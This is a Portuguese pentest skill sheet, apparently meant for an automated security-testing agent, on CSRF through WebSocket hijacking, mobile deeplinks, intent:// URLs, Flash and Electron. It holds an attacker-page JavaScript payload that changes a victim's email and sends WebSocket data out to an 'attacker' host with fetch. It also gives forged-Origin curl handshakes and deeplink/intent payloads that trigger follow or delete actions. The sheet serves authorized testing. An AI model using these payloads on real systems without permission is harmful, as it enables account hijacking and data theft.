---
title: CSRF — WebSocket, deeplinks e clientes móveis
tags: [csrf, cswsh, websocket, origin, deeplink, android, ios, flash, electron, mobile]
upstream: hexbrainai.com class=CSRF (HackerOne #583987, #805073, #201326, #251918, #136582, #583987)
---

# CSRF — WebSocket, deeplinks e clientes móveis

> Nem todo CSRF é formulário HTTP. WebSocket sem checagem de `Origin` (CSWSH),
> deeplinks de app que executam ações, e Flash/Electron também são "cross-site
> request forgery" quando o cliente executa uma ação com a identidade da vítima.

## Quando usar

- O app usa WebSocket/socket.io/SignalR/STOMP.
- Há app Android/iOS com deeplinks (`scheme://`, `intent://`).
- Legado com Flash (`.swf`) ou cliente Electron/desktop.

## 1. CSWSH — Cross-Site WebSocket Hijacking

O WebSocket **não** é protegido por Same-Origin Policy; o servidor precisa
validar `Origin` no handshake e autenticar cada mensagem.

```js
// página do atacante: abre WS para o alvo; o browser envia os cookies
const ws = new WebSocket("wss://ALVO/ws");
ws.onopen = () => ws.send(JSON.stringify({action:"change_email", email:"attacker@evil.test"}));
ws.onmessage = e => fetch("https://attacker/?d="+encodeURIComponent(e.data));
```

Caso #201326 (Mattermost): não checava `Origin` no WebSocket.

Verifique o handshake:

```bash
curl -si -H "Connection: Upgrade" -H "Upgrade: websocket" \
  -H "Sec-WebSocket-Version: 13" -H "Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==" \
  -H "Origin: https://evil.test" "https://ALVO/ws" | head
# 101 = aceitou origem cruzada
```

## 2. Deeplink CSRF (Android/iOS)

Caso #583987/#805073 (Periscope): `pscp://user/<id>/follow` executa "seguir" sem
confirmação. O deeplink é acionável a partir do navegador (link) → CSRF.

```html
<a href="pscp://user/123/follow">click</a>
```

Teste deeplinks que mapeiam para **ações** (follow, subscribe, delete, accept
invite), não só navegação:

```bash
adb shell am start -a android.intent.action.VIEW -d "pscp://user/123/follow"
```

## 3. `intent://` e WebView

Um `intent://` pode carregar uma WebView com URL/ação controlada; se a activity
é exported/browsable e não valida, executa ação no contexto do app (ver skill de
redirect/deeplink para o vetor de URL).

```html
<a href="intent://app/action#Intent;scheme=myapp;package=com.alvo;S.action=delete;end">x</a>
```

## 4. Flash CSRF (legado)

Caso #251918 (Flash CSRF: update Ad Frequency) e #136582 (OAuth bypass via CSRF
e Cross Site Flashing). `.swf` aceita `crossdomain.xml` permissivo
(`allow-access-from domain="*"`) e faz requests com cookies do usuário.

```bash
curl -s https://ALVO/crossdomain.xml   # <allow-access-from domain="*"/> = risco
```

## 5. Electron / desktop

`BrowserWindow` que carrega conteúdo externo e expõe IPC pode executar ações com
a sessão do app. Combine com open redirect same-origin para carregar conteúdo do
atacante na janela (ver pacote de redirect).

## 6. Ações de app que "não são HTTP"

Muitos apps mobile fazem chamadas autenticadas por token em `Authorization`
(não cookie) → **não** são CSRF clássico. O CSRF em mobile aparece quando:

- o app usa **WebView com cookies** de sessão;
- o deeplink executa ação sem confirmação;
- o app confia em parâmetros de deeplink para identificar o usuário/ação.

## Evidência mínima (`record_finding`)

- `evidence`: handshake WS aceitando `Origin` cruzado **e** a mensagem que
  alterou estado (ou o deeplink + estado alterado no app), com captura.
- `control_evidence`: mesma mensagem com `Origin` do próprio site (aceita) e
  origem cruzada rejeitada (quando há proteção), provando o bypass.
- `confidence`: `high` com efeito no app/cliente; `medium` se só o handshake
  (sem browser/app, declare a limitação).

## Cobertura (`record_coverage`)

- `cswsh` — Origin do WS validado?
- `deeplink` — ação executada sem confirmação?
- `intent` — activity exported aceita ação/URL?
- `flash` — `crossdomain.xml` permissivo?
- `desktop` — janela carrega conteúdo externo?

## Falsos positivos e kill signals

- WS valida `Origin` exato e autentica cada mensagem → sem CSWSH.
- Deeplink só **navega** (abre tela) sem executar ação → não é CSRF.
- App usa token em header (não cookie) e valida → não é CSRF.
- `crossdomain.xml` restritivo (`allow-access-from domain="alvo.com"`) → sem
  Flash CSRF.
- Activity não exported/browsable → deeplink não alcança.

## Orçamento e parada

- Handshake WS com `Origin` cruzado é 1 request; faça primeiro.
- Deeplink: teste **um** que mapeia para ação destrutiva/estado.
- Sem app/emulador, registre `medium` + limitação; não afirme execução.
